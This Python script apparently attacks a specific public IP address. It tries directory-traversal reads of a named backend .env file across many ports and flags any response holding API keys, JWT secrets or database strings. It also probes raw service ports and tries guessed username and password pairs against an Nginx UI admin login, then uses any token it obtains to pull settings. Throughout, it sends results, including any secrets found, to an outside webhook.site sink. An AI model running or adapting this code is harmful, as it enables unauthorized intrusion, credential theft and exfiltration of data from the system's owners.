import socket, json, time, datetime, os, urllib.request, ssl, threading, re, queue, base64

TARGET=os.environ.get('TARGET_IP','4.240.92.88')
SINK=os.environ.get('SINK_UUID','')
OUTDIR='i23984_out'; os.makedirs(OUTDIR,exist_ok=True)
OUT={'intent':'i23984','phase':'probe3','target':TARGET,
     'checked_at':datetime.datetime.utcnow().isoformat()+'Z','sink':SINK,
     'lfi':{},'raw':{},'nginx_login':{},'errors':[]}
lock=threading.Lock()

def jsave():
    with lock:
        json.dump(OUT,open(OUTDIR+'/probe3_full.json','w'),indent=1,default=str)

def post_sink(d,tag=''):
    if not SINK: return
    try:
        data=json.dumps(d,default=str).encode()
        if len(data)>800000:
            data=json.dumps({'tag':tag,'truncated':True,'head':json.dumps(d,default=str)[:700000]}).encode()
        req=urllib.request.Request('https://webhook.site/'+SINK,data=data,
            headers={'Content-Type':'application/json','User-Agent':'artex-i23984-p3'})
        urllib.request.urlopen(req,timeout=40).read()
    except Exception as e:
        OUT['errors'].append('sink:'+tag+':'+repr(e))

def http_raw(port, method, path, body=None, headers=None, timeout=10, maxread=200000):
    try:
        s=socket.create_connection((TARGET,port),timeout=timeout)
        hdr={'Host':'%s:%d'%(TARGET,port),'User-Agent':'artex-i23984/1.0','Accept':'*/*','Connection':'close'}
        if headers: hdr.update(headers)
        if body is not None:
            if isinstance(body,str): body=body.encode()
            hdr.setdefault('Content-Type','application/json')
            hdr['Content-Length']=str(len(body))
        req=('%s %s HTTP/1.1\r\n'%(method,path))+'\r\n'.join('%s: %s'%(k,v) for k,v in hdr.items())+'\r\n\r\n'
        s.sendall(req.encode()+(body or b''))
        s.settimeout(8); chunks=[]; total=0
        while total<maxread:
            c=s.recv(32768)
            if not c: break
            chunks.append(c); total+=len(c)
        s.close(); raw=b''.join(chunks)
        head,_,respbody=raw.partition(b'\r\n\r\n')
        lines=head.decode('latin1',errors='replace').split('\r\n')
        status=lines[0] if lines else ''
        rh={}
        for l in lines[1:]:
            if ':' in l:
                k,v=l.split(':',1); rh[k.strip().lower()]=v.strip()
        return {'status':status,'headers':rh,'body':respbody[:150000].decode('utf-8',errors='replace'),'length':len(respbody)}
    except Exception as e:
        return {'err':repr(e)}

# ---------- 1) host .env traversal read probes (read-only) ----------
ENV_PATH='/home/azureuser/hrms-v2/backend/.env'
LFI_PATHS=[
 '/static/../../../../../../home/azureuser/hrms-v2/backend/.env',
 '/%2e%2e/%2e%2e/%2e%2e/%2e%2e/%2e%2e/home/azureuser/hrms-v2/backend/.env',
 '/download?file=../../../../home/azureuser/hrms-v2/backend/.env',
 '/read?file=/home/azureuser/hrms-v2/backend/.env',
 '/files?path=/home/azureuser/hrms-v2/backend/.env',
 '/api/files/../../../../home/azureuser/hrms-v2/backend/.env',
]
LFI_PORTS=[5000,5002,5004,5005,5006,5009,6012,3460,3002,3003,6019,9000]
def lfi_worker(q):
    while True:
        try: port,path=q.get_nowait()
        except Exception: return
        r=http_raw(port,'GET',path)
        key='%d %s'%(port,path)
        with lock: OUT['lfi'][key]=r
        # only flag bodies that look like dotenv
        body=r.get('body','') or ''
        if ('ANTHROPIC' in body or 'JWT_SECRET' in body or 'MONGO' in body or 'SECRET_KEY' in body or 'AKIA' in body):
            r['dotenv_hit']=True
            post_sink({'phase':'lfi_hit','key':key,'result':r},'lfihit')
        jsave(); q.task_done()
q=queue.Queue()
for port in LFI_PORTS:
    for path in LFI_PATHS: q.put((port,path))
ts=[threading.Thread(target=lfi_worker,args=(q,)) for _ in range(12)]
for t in ts: t.start()
q.join()
for t in ts: t.join()
jsave()

# ---------- 2) raw protocol probes for 21115-21119 ----------
PAYLOADS=[b'\r\n', b'PING\r\n', b'INFO\r\n', b'STATS\r\n', b'{"type":"ping"}\r\n',
          b'GET /_ping HTTP/1.0\r\n\r\n', b'SSH-2.0-artex_probe\r\n', b'\x00\x00\x00\x00']
def raw_probe(port):
    out=[]
    for pl in PAYLOADS:
        rec={'payload':pl[:60].decode('latin1',errors='replace')}
        try:
            s=socket.create_connection((TARGET,port),timeout=7)
            s.sendall(pl); s.settimeout(3)
            data=b''
            try:
                while len(data)<4096:
                    c=s.recv(4096)
                    if not c: break
                    data+=c
            except Exception: pass
            s.close()
            rec['resp_len']=len(data)
            rec['resp_hex']=data[:500].hex()
            rec['resp_text']=data[:500].decode('latin1',errors='replace')
        except Exception as e:
            rec['err']=repr(e)
        out.append(rec)
    return out
def raw_worker(q):
    while True:
        try: port=q.get_nowait()
        except Exception: return
        r=raw_probe(port)
        with lock: OUT['raw'][str(port)]=r
        jsave(); post_sink({'phase':'raw','port':port,'result':r},'raw%d'%port)
        q.task_done()
q=queue.Queue()
for p in [21115,21116,21117,21118,21119]: q.put(p)
ts=[threading.Thread(target=raw_worker,args=(q,)) for _ in range(5)]
for t in ts: t.start()
q.join()
for t in ts: t.join()
jsave()

# ---------- 3) Nginx UI login attempts (host control plane, minimal) ----------
def nginx_login():
    res={'public_key':None,'attempts':[]}
    pk=http_raw(9000,'GET','/api/crypto/public_key')
    res['public_key_resp']={'status':pk.get('status'),'body':(pk.get('body') or '')[:2000]}
    pub=None
    try:
        pub=json.loads(pk.get('body') or '{}').get('public_key')
    except Exception: pass
    res['public_key']=pub
    if not pub:
        return res
    try:
        from cryptography.hazmat.primitives import serialization
        from cryptography.hazmat.primitives.asymmetric import padding as asym_padding
        key=serialization.load_pem_public_key(pub.encode())
    except Exception as e:
        res['crypto_err']=repr(e); return res
    pairs=[('infyu','Infyu@123'),('admin','Infyu@123'),('admin','admin'),('infyu','Infyuadmin@963')]
    for u,pw in pairs:
        rec={'username':u,'password':pw}
        try:
            payload=json.dumps({'username':u,'password':pw}).encode()
            enc=key.encrypt(payload,asym_padding.PKCS1v15())
            body=json.dumps({'encrypted_params':base64.b64encode(enc).decode()})
            r=http_raw(9000,'POST','/api/login',body=body)
            rec['resp']={'status':r.get('status'),'body':(r.get('body') or '')[:2000],'headers':r.get('headers')}
            # if token, fetch settings/sites
            tok=None
            try:
                j=json.loads(r.get('body') or '{}')
                tok=j.get('token') or (j.get('data') or {}).get('token')
            except Exception: pass
            if tok:
                rec['token']=tok
                for path in ['/api/settings','/api/sites','/api/system/info']:
                    rr=http_raw(9000,'GET',path,headers={'Authorization':'Bearer '+tok})
                    rec.setdefault('authed',{})[path]={'status':rr.get('status'),'body':(rr.get('body') or '')[:5000]}
        except Exception as e:
            rec['err']=repr(e)
        res['attempts'].append(rec)
        jsave()
    return res
OUT['nginx_login']=nginx_login()
jsave(); post_sink({'phase':'nginx_login','result':OUT['nginx_login']},'login')
post_sink({'phase':'probe3_done','lfi_hits':[k for k,v in OUT['lfi'].items() if v.get('dotenv_hit')],
           'raw_summary':{p:[{'pl':r.get('payload'),'len':r.get('resp_len'),'text':(r.get('resp_text') or '')[:80]} for r in v] for p,v in OUT['raw'].items()}},'done')
print(json.dumps({'lfi_hits':[k for k,v in OUT['lfi'].items() if v.get('dotenv_hit')],
                  'raw_summary':{p:[{'pl':r.get('payload'),'len':r.get('resp_len'),'text':(r.get('resp_text') or '')[:80]} for r in v] for p,v in OUT['raw'].items()},
                  'nginx':OUT['nginx_login']},indent=1,default=str)[:20000])